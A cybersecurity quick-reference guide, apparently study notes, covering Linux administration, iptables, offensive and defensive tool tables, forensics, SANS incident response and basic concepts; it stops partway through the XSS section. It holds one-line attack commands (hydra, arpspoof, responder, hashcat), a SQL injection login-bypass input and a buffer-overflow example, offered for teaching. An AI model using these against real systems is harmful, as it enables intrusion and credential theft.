# 📚 SECTION 12: QUICK REFERENCE & CHECKLISTS

---

## PART 1: SYSTEM ADMINISTRATION QUICK REFERENCE

### File & Directory Operations

| Task | Command | Notes | Example |
|------|---------|-------|---------|
| **List files** | `ls -lah` | Long format, all, human-readable | Shows permissions, size, hidden files |
| **Current directory** | `pwd` | Print working directory | Verify location in filesystem |
| **Change directory** | `cd /path` | Navigate filesystem | `cd ..` (parent), `cd ~` (home) |
| **Copy files** | `cp file1 file2` | Single file copy | `cp -R dir1 dir2` (recursive) |
| **Move/Rename** | `mv oldname newname` | Move or rename | `mv file.txt /path/to/` |
| **Delete files** | `rm file` | Delete permanently | `rm -rf dir/` (recursive, force) |
| **Create directory** | `mkdir dirname` | Make directory | `mkdir -p path/to/dir` (create parent) |
| **Create file** | `touch filename` | Create empty file | Sets timestamp if exists |
| **Edit files** | `nano`, `vim`, `vi` | Text editors | nano (beginner), vim (advanced) |
| **View file** | `cat file` | Print to stdout | `head`, `tail`, `less` for large files |
| **Search in files** | `grep pattern file` | Find text | `grep -r pattern .` (recursive) |
| **File count** | `wc -l file` | Line count | `wc -w` (words), `wc -c` (bytes) |
| **File type** | `file filename` | Identify type | Shows binary, text, image, etc. |

### Permissions & Ownership

| Task | Command | Notes | Example |
|------|---------|-------|---------|
| **Change permissions** | `chmod` | Modify file permissions | `chmod +x file` (executable) |
| **Numeric chmod** | `chmod 755 file` | `rwx r-x r-x` | Read (4), Write (2), Execute (1) |
| **Change owner** | `chown user:group file` | Change user/group | `chown -R user dir/` (recursive) |
| **View permissions** | `ls -l` | Shows rwxrwxrwx format | First character: file type |

### System Information & Monitoring

| Task | Command | Notes | Output |
|------|---------|-------|--------|
| **Disk space** | `df -h` | Filesystem usage | Size, used, available, mount point |
| **Directory size** | `du -sh /path` | Directory size | `-s` (summary), `-h` (human-readable) |
| **Memory usage** | `free -h` | RAM/swap usage | Total, used, free, buffers |
| **Process monitor** | `top`, `htop` | Real-time processes | CPU, memory, PID, running time |
| **Running processes** | `ps aux` | All running processes | User, PID, CPU%, memory |
| **Kernel info** | `uname -a` | System information | Kernel, OS, architecture |
| **CPU info** | `lscpu` | CPU specifications | Cores, threads, cache, architecture |
| **Hardware list** | `lshw` | Full hardware inventory | Motherboard, RAM, storage, devices |
| **Block devices** | `lsblk` | Storage devices | Disks, partitions, mount points |
| **Uptime** | `uptime` | System running time | Days/hours online, load average |
| **Hostname** | `hostname` | System name | FQDN: `hostname -f` |
| **Current user** | `whoami` | Current username | Useful in scripts |
| **User groups** | `groups` | User's groups | Group membership |
| **Logged in users** | `who`, `w` | Active users | Login time, idle time, terminal |
| **Last logins** | `lastlog` | User login history | Last login per user |

### File Archiving & Compression

| Task | Command | Notes | Example |
|------|---------|-------|---------|
| **Create tar** | `tar -cvf archive.tar file` | Create archive | `-c` create, `-v` verbose, `-f` file |
| **Extract tar** | `tar -xvf archive.tar` | Extract archive | `-x` extract |
| **Gzip compress** | `tar -czvf archive.tar.gz file` | Tar + gzip | `-z` for gzip compression |
| **Gzip extract** | `tar -xzvf archive.tar.gz` | Extract compressed | Decompresses automatically |
| **Zip create** | `zip -r archive.zip file` | ZIP archive | Recursive `-r` for directories |
| **Zip extract** | `unzip archive.zip` | Extract ZIP | `-l` (list), `-t` (test) |

---

## PART 2: NETWORKING & TRAFFIC ANALYSIS

### Network Configuration

| Task | Command | Notes | Example |
|------|---------|-------|---------|
| **IP address** | `ip addr`, `ifconfig` | View network config | Modern: `ip`, Legacy: `ifconfig` |
| **Routing table** | `ip route`, `route` | View routes | Default gateway, subnet routes |
| **Add route** | `ip route add 10.0.0.0/24 via 192.168.1.1` | Add static route | Persist in `/etc/network/interfaces` |
| **DNS settings** | `cat /etc/resolv.conf` | View DNS servers | Nameserver entries |
| **Change DNS** | Edit `/etc/resolv.conf` | Update DNS | Or use NetworkManager |
| **ARP table** | `arp -a`, `ip neigh` | View ARP entries | IP to MAC mapping |
| **Promiscuous mode** | `ip link set eth0 promisc on` | Capture all traffic | `off` to disable |

### Network Testing & Troubleshooting

| Task | Command | Notes | Example |
|------|---------|-------|---------|
| **Ping** | `ping host` | Test connectivity | `-c` count (Linux), `-n` count (Windows) |
| **Traceroute** | `traceroute host` | Path to destination | Windows: `tracert` |
| **DNS lookup** | `dig domain`, `nslookup domain` | Query DNS | `dig +short` (brief), `dig @8.8.8.8` (specific server) |
| **DNS reverse** | `dig -x 8.8.8.8` | Reverse lookup | Find hostname from IP |
| **Host lookup** | `host domain` | Simple DNS query | Shorter output than dig |
| **DNS enumeration** | `dnsrecon -d domain` | Full DNS reconnaissance | Subdomains, MX, NS records |
| **Show connections** | `netstat -an`, `ss -tuln` | Active connections | `-t` TCP, `-u` UDP, `-n` numeric |
| **Show listening** | `netstat -tulpn` | Listening ports | `-p` shows process name |
| **Check if port open** | `telnet host port` | Test port response | Or `nc -zv host port` (netcat) |
| **Whois lookup** | `whois domain` | Domain registration info | Owner, registrar, expiry |

### Packet Capture & Analysis

| Task | Command | Notes | Example |
|------|---------|-------|---------|
| **Capture packets** | `tcpdump -i eth0 -w file.pcap` | Record traffic | `-i` interface, `-w` write file |
| **Capture filter** | `tcpdump tcp port 80` | Only HTTP traffic | `tcp port 443`, `src 192.168.1.100` |
| **Read capture** | `tcpdump -r file.pcap` | Read saved capture | `-n` numeric IPs, `-vv` verbose |
| **Wireshark GUI** | `wireshark` | Graphical analyzer | Point-click, colored filters |
| **Tshark CLI** | `tshark -r file.pcap` | Command-line Wireshark | `-Y` display filter, `-T` output format |
| **Extract data** | `tshark -r file.pcap -Y http` | Filter specific protocol | Can extract HTTP objects |

---

## PART 3: LINUX FIREWALL & NETFILTER (iptables)

### iptables Basics

```
Three chains in filter table:
├─ INPUT: Packets destined for this machine
├─ OUTPUT: Packets originating from this machine
└─ FORWARD: Packets passing through (router mode)

Actions available:
├─ ACCEPT: Allow packet through
├─ DROP: Silently discard packet
├─ REJECT: Discard with error message
└─ LOG: Log packet then continue to next rule
```

### iptables Commands

| Task | Command | Notes |
|------|---------|-------|
| **List rules** | `iptables -L -n -v` | View current rules, numeric IPs |
| **Default policy** | `iptables -P INPUT DROP` | Set default action for chain |
| **Add rule** | `iptables -A INPUT -p tcp --dport 22 -j ACCEPT` | Append rule to chain |
| **Insert rule** | `iptables -I INPUT 1 -p tcp --dport 22 -j ACCEPT` | Insert at position 1 (highest priority) |
| **Delete rule** | `iptables -D INPUT 1` | Delete rule by line number |
| **Flush chain** | `iptables -F INPUT` | Remove all rules from chain |
| **Save rules** | `iptables-save > /etc/iptables.rules` | Persist rules across reboot |
| **Load rules** | `iptables-restore < /etc/iptables.rules` | Load saved rules |

### Common iptables Examples

```bash
# Default deny, allow specific ports
iptables -P INPUT DROP
iptables -P FORWARD DROP
iptables -P OUTPUT ACCEPT

# Allow loopback (important!)
iptables -A INPUT -i lo -j ACCEPT

# Allow established connections
iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT

# Allow SSH (port 22)
iptables -A INPUT -p tcp --dport 22 -j ACCEPT

# Allow HTTP (port 80)
iptables -A INPUT -p tcp --dport 80 -j ACCEPT

# Allow HTTPS (port 443)
iptables -A INPUT -p tcp --dport 443 -j ACCEPT

# Allow specific IP
iptables -A INPUT -s 192.168.1.100 -j ACCEPT

# Block specific IP
iptables -A INPUT -s 10.0.0.50 -j DROP

# Rate limiting (max 10 connections per minute)
iptables -A INPUT -p tcp --dport 80 -m limit --limit 10/min -j ACCEPT

# Log dropped packets
iptables -A INPUT -j LOG --log-prefix "DROPPED: "
iptables -A INPUT -j DROP
```

---

## PART 4: OFFENSIVE & DEFENSIVE SECURITY TOOLS

### Reconnaissance & Information Gathering

| Category | Tools | Purpose | Example |
|----------|-------|---------|---------|
| **Network scanning** | `nmap` | Port discovery, service detection | `nmap -sV -p- target.com` |
| **Domain info** | `whois`, `dig`, `host` | Registrant, DNS records | `whois domain.com` |
| **DNS enumeration** | `dnsrecon`, `dnsenum` | Subdomain discovery | `dnsrecon -d domain.com` |
| **Email harvesting** | `theHarvester` | Find emails, subdomains | `theHarvester -d domain.com -b google` |
| **Web crawling** | `wget`, `curl` | Download pages, scripts | `wget -r domain.com` |
| **SSL/TLS cert** | `openssl s_client` | Certificate details | `openssl s_client -connect site.com:443` |

### Web Application Testing

| Tool | Purpose | Vulnerabilities | Notes |
|------|---------|-----------------|-------|
| **Burp Suite** | Web proxy & scanner | XSS, SQLi, CSRF, LFI/RFI | Industry standard, paid |
| **Nikto** | Web vulnerability scanner | Known CVEs, config issues | Fast, CLI-based |
| **OWASP ZAP** | Web scanner & proxy | OWASP Top 10 vulnerabilities | Free alternative to Burp |
| **SQLmap** | SQL injection tool | SQLi in parameters, cookies | Automated exploitation |
| **WPScan** | WordPress scanner | Plugin vulns, user enumeration | WordPress-specific |

### Credential & Encryption Testing

| Tool | Purpose | Notes | Command |
|------|---------|-------|---------|
| **Hashcat** | GPU password cracking | Supports 300+ hash types | `hashcat -m 0 hash.txt wordlist.txt` |
| **John the Ripper** | CPU password cracking | Auto hash detection | `john --wordlist=wordlist.txt hash.txt` |
| **Hydra** | Network password brute force | SSH, FTP, HTTP, RDP, etc. | `hydra -l user -P pass.txt ftp://target` |
| **Medusa** | Similar to Hydra | Parallel, fast | `medusa -h target -u user -P pass.txt -M ssh` |
| **Crunch** | Wordlist generator | Custom dictionaries | `crunch 8 12 -o wordlist.txt` |
| **CeWL** | Website word extraction | Custom wordlists from site | `cewl -d 5 -w wordlist.txt domain.com` |

### System Enumeration

| Tool | Target | Purpose | Command |
|------|--------|---------|---------|
| **enum4linux** | Windows/Samba | SMB enumeration | `enum4linux -a target.com` |
| **Smbclient** | SMB shares | Browse/access shares | `smbclient -L //target` |
| **netexec** | SMB/Active Directory | Credential validation | `netexec smb target.com -u user -p pass` |
| **ldapsearch** | LDAP/Active Directory | User/group enumeration | `ldapsearch -h target -x -s base` |

### Exploitation Frameworks

| Tool | Purpose | Capabilities | Notes |
|------|---------|--------------|-------|
| **Metasploit** | Exploitation framework | 1000+ exploits, payloads | Use MSFvenom for standalone payloads |
| **Msfvenom** | Payload generator | Generate malware, shell code | Can obfuscate, avoid AV |
| **Searchsploit** | Exploit database | Search local Exploit-DB | CLI version of Exploit-DB |

### Post-Exploitation Tools

| Tool | Purpose | What it does | OS |
|------|---------|--------------|-----|
| **Mimikatz** | Credential dumping | Extract plaintext passwords, hashes, tokens | Windows |
| **PowerUp** | Privilege escalation | Find vulnerable services, weak permissions | Windows/PowerShell |
| **WinPEAS** | Windows enumeration | Scan for PrivEsc vectors | Windows |
| **LinPEAS** | Linux enumeration | Find sudoers, SUID, capability escalations | Linux |
| **pspy** | Process monitoring | Monitor process execution | Linux |

### Network Attack Tools

| Tool | Attack Type | Purpose | Example |
|------|-------------|---------|---------|
| **Responder** | LLMNR/NBT-NS poisoning | Capture credentials | `responder -I eth0` |
| **Ettercap** | MITM, ARP spoofing | Network sniffing, data injection | GUI or CLI |
| **Evil Twin** | Rogue AP | Create fake WiFi network | Capture credentials |
| **Arpspoof** | ARP poisoning | Redirect traffic | `arpspoof -i eth0 -t victim gateway` |
| **Bettercap** | Network reconnaissance | Spoofing, sniffing, injection | Modern, powerful |

### Wireless Attacks

| Tool | Purpose | Wireless Target |
|------|---------|-----------------|
| **airmon-ng** | Monitor mode | Enable packet capture on WiFi |
| **airodump-ng** | Network discovery | Find WiFi networks, clients |
| **aireplay-ng** | WiFi attacks | Deauth, injection, replay |
| **wifite** | Automated WiFi cracking | WPA/WPA2 cracking framework |
| **reaver** | WPS attacks | Brute force WPS PIN |
| **hashcat** | WPA password cracking | Dictionary/brute force on handshakes |

### Cloud & API Testing

| Tool | Purpose | Tests |
|------|---------|-------|
| **curl** | HTTP requests | Test APIs manually |
| **Postman** | API testing | Collections, automation, monitoring |
| **CloudMapper** | AWS visualization | See AWS architecture, misconfiguration |
| **ScoutSuite** | Cloud security | Azure, AWS, GCP misconfigurations |

### Wireless Hardware Tools

| Device | Purpose | Range |
|--------|---------|-------|
| **HackRF** | SDR transceiver | 1 MHz - 6 GHz, can transmit |
| **RTL-SDR** | Cheap SDR receiver | 24 MHz - 1700 MHz, receive only |
| **USRP** | Advanced SDR | Professional research/testing |
| **Lime SDR** | Full duplex SDR | For 5G research, cellular testing |

---

## PART 5: FORENSICS & INCIDENT RESPONSE

### Memory Forensics

| Tool | Purpose | Use Case | Notes |
|------|---------|----------|-------|
| **Volatility** | Memory analysis | Malware detection, process inspection | Supports Windows, Linux, Mac |
| **FTK Imager** | Memory/disk capture | Evidence collection | Commercial tool |
| **DumpIt** | Memory dump | Extract RAM to file | Quick & reliable |
| **Belkasoft** | Forensic framework | Memory & disk analysis | Commercial |

### Disk Forensics

| Tool | Purpose | Notes |
|------|---------|-------|
| **Autopsy** | Forensic browser | GUI for Sleuthkit, file recovery |
| **Sleuthkit** | Forensic command-line | NTFS, FAT, HFS analysis |
| **dd** | Disk imaging | Raw sector copy | `dd if=/dev/sda of=image.dd` |
| **ddrescue** | Rescue imaging | Handles bad sectors gracefully |

### Log Analysis & SIEM

| Tool | Purpose | Capabilities |
|------|---------|--------------|
| **grep, awk, sed** | Log parsing | Text filtering & transformation |
| **Splunk** | SIEM (paid) | Log indexing, visualization, alerting |
| **ELK Stack** | SIEM (free) | Elasticsearch, Logstash, Kibana |
| **Graylog** | SIEM | Open source, good visualization |

### Network Forensics

| Tool | Purpose | Analysis |
|------|---------|----------|
| **Wireshark** | Packet analysis | GUI, color-coded protocols |
| **Tshark** | CLI packet analysis | Scripting, automation |
| **tcpdump** | Packet capture | Lightweight, no analysis |
| **Xplico** | Network forensics | Reconstructs files, emails, VoIP |
| **NetworkMiner** | Automated packet analysis | Extracts artifacts automatically |

### Malware Analysis

| Tool | Purpose | Environment |
|------|---------|-------------|
| **x32dbg / x64dbg** | Debugger | Debug 32/64-bit Windows |
| **Ghidra** | Disassembler | Reverse engineer binaries |
| **IDA Pro** | Professional disassembly | Industry standard (expensive) |
| **dnSpy** | .NET analyzer | Debug/decompile C# apps |
| **dotPeek** | .NET decompiler | JetBrains tool, powerful |
| **Cutter** | GUI Radare2 | User-friendly disassembly |

### Evidence Integrity

| Tool | Purpose | Usage |
|------|---------|-------|
| **sha256sum** | Hash verification | `sha256sum file` generates checksum |
| **md5sum** | Legacy hashing | Weak, avoid for security |
| **gpg** | Digital signatures | Sign evidence for authentication |
| **openssl** | Certificate/signature | Crypto verification |

---

## PART 6: SANS INCIDENT RESPONSE METHODOLOGY

### Phase 1: PREPARATION

**Goal:** Be ready before incident occurs

```
Activities:
✓ Develop incident response plan
✓ Create IR team with defined roles
✓ Establish communication procedures
✓ Gather tools and resources
✓ Create baselines (know normal state)
✓ Train team regularly
✓ Set up monitoring systems
✓ Create playbooks for common incidents
```

### Phase 2: IDENTIFICATION

**Goal:** Detect and confirm incident

```
Activities:
✓ Monitor for anomalies
✓ Correlate alerts
✓ Confirm incident is real (not false positive)
✓ Determine scope (how many systems?)
✓ Categorize severity (low, medium, high, critical)
✓ Document initial findings
✓ Alert stakeholders
✓ Begin chain of custody for evidence
```

### Phase 3: CONTAINMENT

**Goal:** Stop the attack and limit damage

**Short-term containment (immediate):**
```
✓ Isolate affected systems
✓ Disable compromised accounts
✓ Block attacker's IP at firewall
✓ Take network packet capture
✓ Preserve evidence
✓ Do NOT turn off systems (preserve RAM)
```

**Long-term containment (hours/days):**
```
✓ Apply patches/fixes
✓ Update firewall rules
✓ Reset passwords
✓ Monitor for lateral movement
✓ Implement additional controls
```

### Phase 4: ERADICATION

**Goal:** Remove attacker and malware

```
Activities:
✓ Find all compromised systems
✓ Remove malware/backdoors
✓ Patch vulnerabilities
✓ Close attacker access points
✓ Verify eradication with scans
✓ Update antivirus signatures
✓ Reset all credentials
```

### Phase 5: RECOVERY

**Goal:** Restore systems to normal operation

```
Activities:
✓ Restore from clean backups
✓ Boot systems safely
✓ Verify functionality
✓ Reconnect to network gradually
✓ Monitor closely for reinfection
✓ Communicate recovery status
✓ Verify business functionality
```

### Phase 6: LESSONS LEARNED

**Goal:** Improve for next time

```
Activities:
✓ Complete incident timeline
✓ Determine root cause
✓ Identify detection gaps
✓ Plan improvements
✓ Update policies/procedures
✓ Implement preventive controls
✓ Share findings with organization
✓ Document for future reference
✓ Schedule follow-up verification
```

---

## PART 7: INCIDENT RESPONSE LIVE RESPONSE

### Windows Live Response Collection

```bash
# Process information
wmic process list brief          # All running processes
tasklist /svc                   # Processes with services
Get-Process | Export-CSV proc.csv  # PowerShell listing

# Network connections
netstat -anob                   # Connections with process names
netstat -na                     # All connections, numeric
ipconfig /all                   # Network configuration
arp -a                          # ARP table

# Registry queries (evidence of persistence)
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\System\CurrentControlSet\Services

# Account information
net user                        # Local users
net user administrator          # Specific user details
net localgroup administrators   # Admin group members
Get-LocalUser | Select Name,LastLogon

# Scheduled tasks
tasklist /svc | find "Schedule"
schtasks /query /fo LIST

# Services running
Get-Service | Where-Object {$_.Status -eq "Running"}
```

### Linux Live Response Collection

```bash
# Process information
ps auxww                        # All processes, wide format
ps aux | grep -i suspicious     # Search for process
pstree                          # Process tree (parent-child)

# Network information
netstat -tulpn                  # Listening ports with PID
ss -tuln                        # Modern alternative to netstat
netstat -an | grep ESTABLISHED  # Active connections
ip addr show                    # IP addresses
arp -a                          # ARP table

# User/login information
lastlog                         # Last login per user
who                             # Currently logged in users
w                               # User activity details
ac -p                           # Connect time per user

# System startup
cat /etc/crontab                # Cron jobs
ls -la /etc/cron.d/             # System cron jobs
cat /etc/passwd                 # User accounts
cat /etc/shadow                 # Password hashes (if available)

# Network listeners
lsof -i                         # List open network files
lsof -p PID                     # Files opened by process

# Filesystem
find / -name "*suspicious*"     # Search for files
stat /path/to/file              # File metadata (timestamps)
ls -lat /var/log/               # Recent log files
```

### Quick Evidence Collection Script

```bash
#!/bin/bash
# Quick incident response collection

HOSTNAME=$(hostname)
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
EVIDENCE_DIR="evidence_${HOSTNAME}_${TIMESTAMP}"

mkdir -p "$EVIDENCE_DIR"
cd "$EVIDENCE_DIR"

echo "[+] Collecting evidence at $TIMESTAMP"

# System information
echo "[*] Collecting system info..."
uname -a > system_info.txt
date >> system_info.txt
id >> system_info.txt

# Network information
echo "[*] Collecting network info..."
ifconfig > network_config.txt
netstat -tulpn > listening_ports.txt
netstat -an > all_connections.txt
arp -a > arp_table.txt
ip route > routing_table.txt

# Process information
echo "[*] Collecting process info..."
ps auxww > running_processes.txt
pstree > process_tree.txt

# User information
echo "[*] Collecting user info..."
lastlog > lastlog.txt
who > who.txt
cat /etc/passwd > passwd_file.txt

# Log files
echo "[*] Collecting logs..."
cp -r /var/log logs/

# Create archive
echo "[+] Creating archive..."
cd ..
tar czf "${EVIDENCE_DIR}.tar.gz" "$EVIDENCE_DIR"
sha256sum "${EVIDENCE_DIR}.tar.gz" > "${EVIDENCE_DIR}.tar.gz.sha256"

echo "[+] Evidence collection complete"
echo "[+] Archive: ${EVIDENCE_DIR}.tar.gz"
echo "[+] Hash: $(cat ${EVIDENCE_DIR}.tar.gz.sha256)"
```

---

## PART 8: NETWORK FORENSICS TOOLS

### Xplico - Network Forensic Analysis Tool

```
What it does:
- Reconstructs files/data from packet captures
- Extracts emails, HTTP traffic, VoIP calls
- Identifies conversations
- Automatic artifact extraction

Installation:
On Debian/Ubuntu: apt-get install xplico

Usage:
1. Open Wireshark capture (PCAP)
2. Export to Xplico
3. Analyze artifacts:
   - HTTP objects (images, documents)
   - Email messages
   - VoIP calls
   - FTP files
   - DNS queries

Output:
- Extracted files in organized folders
- Timeline of communications
- Conversation transcripts
```

### NetworkMiner

```
Features:
- Automatic network artifact extraction
- No configuration needed
- Fast analysis
- Good for quick triage

Extracts:
- Files transferred
- Credentials transmitted
- Chat messages
- Emails
- DNS queries
- Operating systems
- Web server banners

Use case:
- Quick breach assessment
- Identify data exfiltration
- Find compromised credentials
```

---

## PART 9: CLOUD & MODERN INFRASTRUCTURE

### Virtualization Platforms

| Platform | Type | Use Case | Notes |
|----------|------|----------|-------|
| **VirtualBox** | Hypervisor | Personal labs | Free, good for learning |
| **VMware** | Hypervisor | Enterprise | More features, paid |
| **Hyper-V** | Hypervisor | Windows integration | Built-in Windows (Pro+) |
| **KVM** | Hypervisor | Linux | Linux-native, high performance |
| **Proxmox** | Hypervisor | Open source | Full KVM + container support |

### Virtual Machine Networking Modes

| Mode | Connectivity | Use Case | Notes |
|------|--------------|----------|-------|
| **NAT** | Outbound only | Default, internet access | VM behind NAT, can't be reached |
| **Bridged** | Like physical | VM on same subnet | Looks like physical machine |
| **Internal** | Only other VMs | Isolated lab | No host/internet access |
| **Host-Only** | VM + host only | Development | VM talks to host, not internet |
| **NAT Network** | Multiple VMs | Shared NAT | VMs can talk to each other |

### Cloud Security Checklist

```
AWS/Azure/GCP Security:
✓ Review IAM permissions (least privilege)
✓ Enable MFA on all accounts
✓ Audit S3/blob storage access (public?)
✓ Check CloudTrail logging (who did what)
✓ Review network ACLs and security groups
✓ Scan for exposed credentials
✓ Verify encryption in transit and at rest
✓ Check for orphaned resources
✓ Review VPC configuration
✓ Audit API keys/service account permissions
✓ Monitor costs (unusual activity = intrusion)
```

---

## PART 10: COMPLIANCE & GOVERNANCE CHECKLIST

### Policy Framework

| Component | Purpose | Items to Document |
|-----------|---------|-------------------|
| **AUP** | Acceptable use | What users can/cannot do |
| **Password Policy** | Credential standards | Length, complexity, expiration |
| **Incident Response** | Breach procedures | Who to call, what to do |
| **Data Classification** | Data sensitivity | Public, Internal, Confidential, Restricted |
| **Access Control** | Permission grants | Approval process, periodic review |
| **Backup Policy** | Data recovery | Frequency, retention, testing |
| **Change Management** | System updates | Approval, testing, rollback |
| **Vendor Management** | Third-party risk | Assessment, contracts, SLA |

### Risk Assessment Process

```
1. IDENTIFY ASSETS
   └─ Data, systems, infrastructure

2. IDENTIFY THREATS
   └─ What could go wrong?

3. IDENTIFY VULNERABILITIES
   └─ What weaknesses exist?

4. ANALYZE IMPACT
   └─ Business consequences

5. DETERMINE LIKELIHOOD
   └─ How probable?

6. CALCULATE RISK
   └─ Impact × Likelihood

7. TREAT RISK
   └─ Mitigate, accept, transfer, or avoid
```

### Compliance Verification

| Standard | Focus | Audit Frequency |
|----------|-------|-----------------|
| **ISO 27001** | Information security management | Annual |
| **NIST CSF** | Cybersecurity framework | Continuous |
| **CIS Controls** | Practical security controls | Annual |
| **PCI DSS** | Payment card security | Annual |
| **HIPAA** | Healthcare data | Annual |
| **SOX** | Financial systems | Annual |
| **GDPR** | Personal data protection | Continuous |

---

## PART 11: SCRIPTING & AUTOMATION

### Scheduled Tasks (Automation)

#### Linux - Cron

```bash
# Edit crontab
crontab -e

# Format: minute hour day month weekday command
# Minute: 0-59
# Hour: 0-23
# Day: 1-31
# Month: 1-12
# Weekday: 0-6 (0=Sunday)

# Run every day at 2 AM
0 2 * * * /usr/local/bin/backup.sh

# Run every hour
0 * * * * /usr/local/bin/hourly_check.sh

# Run every 15 minutes
*/15 * * * * /usr/local/bin/frequent_task.sh

# Run on weekdays at 9 AM
0 9 * * 1-5 /usr/local/bin/weekday_job.sh

# View crontab
crontab -l

# Remove crontab
crontab -r
```

#### Windows - Task Scheduler

```powershell
# Create scheduled task via PowerShell
$Action = New-ScheduledTaskAction -Execute "C:\path\to\script.ps1"
$Trigger = New-ScheduledTaskTrigger -At 2:00AM -Daily
Register-ScheduledTask -Action $Action -Trigger $Trigger -TaskName "MyTask"

# View scheduled tasks
Get-ScheduledTask | Select TaskName, State

# Remove scheduled task
Unregister-ScheduledTask -TaskName "MyTask"
```

### File Parsing with Python

```python
# Parse CSV file
import csv

with open('data.csv', 'r') as f:
    reader = csv.DictReader(f)
    for row in reader:
        print(row['username'], row['ip_address'])

# Parse log file with regex
import re

with open('access.log', 'r') as f:
    for line in f:
        match = re.search(r'(\d+\.\d+\.\d+\.\d+).*"([A-Z]+)', line)
        if match:
            ip, method = match.groups()
            print(f"IP: {ip}, Method: {method}")

# Parse JSON
import json

with open('data.json', 'r') as f:
    data = json.load(f)
    for item in data['items']:
        print(item['id'], item['name'])
```

### Mass Scanning with Bash

```bash
#!/bin/bash
# Scan multiple hosts

TARGETS="192.168.1.1 192.168.1.2 192.168.1.3"

for target in $TARGETS; do
    echo "[*] Scanning $target..."
    nmap -p 22,80,443 $target -oN "$target.txt"
done

# Or with CIDR notation
for host in {1..254}; do
    ip="192.168.1.$host"
    ping -c 1 $ip &
done
wait
```

### API Integration with Python

```python
import requests
import json

# GET request
response = requests.get('https://api.example.com/users')
data = response.json()

# POST request
headers = {'Content-Type': 'application/json'}
payload = {'username': 'admin', 'action': 'query'}
response = requests.post('https://api.example.com/action', 
                        json=payload, 
                        headers=headers)

# With authentication
auth = ('username', 'password')
response = requests.get('https://api.example.com/data', auth=auth)

# Save results
with open('results.json', 'w') as f:
    json.dump(data, f, indent=2)
```

---

## PART 12: QUICK SECURITY TIPS & BEST PRACTICES

### Data Protection

```
✓ ENCRYPT SENSITIVE DATA
  - At rest: Full disk encryption, encrypted databases
  - In transit: TLS/SSL for all communications
  - Key management: Proper key storage and rotation

✓ BACKUP & RECOVERY
  - Multiple backup locations
  - Test recovery regularly (not just backup)
  - Keep offline backup (ransomware protection)
  - Document recovery procedure
  - Measure RTO (Recovery Time Objective)
```

### Network Security

```
✓ SEGMENT NETWORKS
  - Use VLANs to separate trust zones
  - Firewall between segments
  - Minimize trust within network
  - Monitor inter-segment traffic

✓ ZERO TRUST ARCHITECTURE
  - Verify every access request
  - Assume breach mentality
  - Micro-segmentation
  - Continuous verification
```

### Access Control

```
✓ USE MFA EVERYWHERE
  - All critical systems
  - VPN access required
  - Administrative accounts
  - Cloud services

✓ LEAST PRIVILEGE
  - Users get minimum needed access
  - Regular access reviews
  - Remove unused access
  - Separate sensitive duties
```

### Monitoring & Logging

```
✓ MONITOR LOGS CONTINUOUSLY
  - SIEM for correlation
  - Real-time alerting
  - Log retention per compliance
  - Immutable logs (can't be deleted)

✓ SECURITY MONITORING
  - EDR for endpoints
  - IDS/IPS for network
  - Web Application Firewall
  - User behavior analytics
```

### Application Security

```
✓ VALIDATE INPUT & OUTPUT
  - Never trust user input
  - Whitelist acceptable values
  - Escape special characters
  - Prevent injection attacks

✓ SECURE DEVELOPMENT
  - Code review before deploy
  - Security testing
  - SAST/DAST tools
  - Dependency scanning
```

### Software Updates

```
✓ KEEP FIRMWARE & SOFTWARE UPDATED
  - Monthly patching schedule
  - Critical patches immediately
  - Test before production
  - Maintain rollback capability

✓ PATCH MANAGEMENT
  - Inventory all systems
  - Track patch compliance
  - Automate where possible
  - Monitor for unpatched systems
```

### Third-Party Risk

```
✓ AUDIT 3RD-PARTY SERVICES
  - Review security posture
  - Request audit results (SOC 2)
  - Check SLA terms
  - Regular reassessment
  - Contracts include security requirements

✓ VENDOR MANAGEMENT
  - Data processing agreements
  - Incident notification requirements
  - Data location/residency
  - Termination procedures
```

### Incident Response

```
✓ HAVE INCIDENT RESPONSE PLAN
  - Documented procedures
  - Trained team
  - Communication plan
  - Practice regularly (tabletops)

✓ DISASTER RECOVERY
  - RTO/RPO defined
  - Regular backups tested
  - Alternate site capability
  - Communication procedures
```

---

## PART 13: COMMON CYBERSECURITY CONCEPTS

### Cryptographic Hashing

```
Purpose: Verify data integrity

Properties:
- Deterministic: Same input = same output
- Avalanche effect: Small input change = completely different hash
- One-way: Cannot reverse hash to get original
- Collision-resistant: Hard to find two inputs with same hash

Common algorithms:
- MD5: 128-bit (broken, don't use)
- SHA-1: 160-bit (deprecated)
- SHA-256: 256-bit (standard)
- SHA-512: 512-bit (strong)

Use cases:
- File integrity: Compare hash before/after
- Password storage: Hash password, not plaintext
- Digital signatures: Sign hash of document
```

### Encryption Types

```
SYMMETRIC (Same key for encrypt/decrypt):
- Fast, efficient
- Key must be shared securely
- Examples: AES, DES, 3DES, RC4

ASYMMETRIC (Public/private key pair):
- Slower than symmetric
- Public key distributed freely
- Private key kept secret
- Examples: RSA, ECC, Diffie-Hellman

HYBRID (Combine both):
- Use asymmetric to share symmetric key
- Use symmetric for actual data encryption
- Best of both worlds
- Example: TLS/SSL
```

### Digital Signatures

```
Process:
1. Hash the document
2. Encrypt hash with sender's private key
3. Send document + encrypted hash
4. Recipient decrypts hash with sender's public key
5. Compare decrypted hash with hash of received document
6. If match: Document not modified, sender authentic

Guarantees:
✓ Authentication: Proves sender identity
✓ Non-repudiation: Sender cannot deny sending
✓ Integrity: Document not modified
```

### Buffer Overflows

```
What is a buffer?
- Allocated memory for storing data
- Has maximum size
- Accessing beyond size = memory corruption

Attack:
- Write more data than buffer size
- Overflow into adjacent memory
- Overwrite function pointers, return addresses
- Jump to malicious code

Example:
char buffer[10];
strcpy(buffer, "This is way too long");  // Overflow!

Defense:
- Use safe functions (strncpy instead of strcpy)
- Stack canaries (detect overflow)
- ASLR (randomize memory addresses)
- DEP/NX (prevent code execution from data)
```

### SQL Injection

```
What:
- Attacker inserts SQL commands into input fields
- Application concatenates into SQL query
- Malicious SQL executes in database

Example:
Query: SELECT * FROM users WHERE username = 'INPUT'
Input: admin' OR '1'='1
Result: SELECT * FROM users WHERE username = 'admin' OR '1'='1'
Returns all users (bypasses login)

Defense:
- Parameterized queries / prepared statements
- Input validation and sanitization
- Least privilege database accounts
- Web Application Firewall
```

### Cross-Site Scripting (XSS)

```
What:
- Attacker injects JavaScript into web page
- Victim's browser executes malicious script
- Can steal cookies, session tokens, redirect

Types:
1. Stored (persistent): Malicious script saved in database
